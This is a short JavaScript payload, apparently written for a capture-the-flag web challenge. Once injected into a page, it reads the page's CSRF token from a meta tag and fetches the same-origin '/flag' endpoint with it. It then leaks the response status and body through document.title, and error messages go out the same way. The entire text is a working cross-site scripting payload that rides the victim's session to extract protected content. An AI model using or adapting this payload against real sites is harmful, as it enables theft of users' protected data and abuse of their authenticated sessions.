document.title="EXTJS_RAN";
(async()=>{try{
  const m=document.querySelector('meta[name="csrf-token"]');
  const r=await fetch('/flag',{headers:{'X-CSRF-Token':(m?m.content:'NOMETA')}});
  const t=await r.text();
  document.title="FLAG["+r.status+"]:"+t;
}catch(e){document.title="FETCHERR:"+String(e);}})();
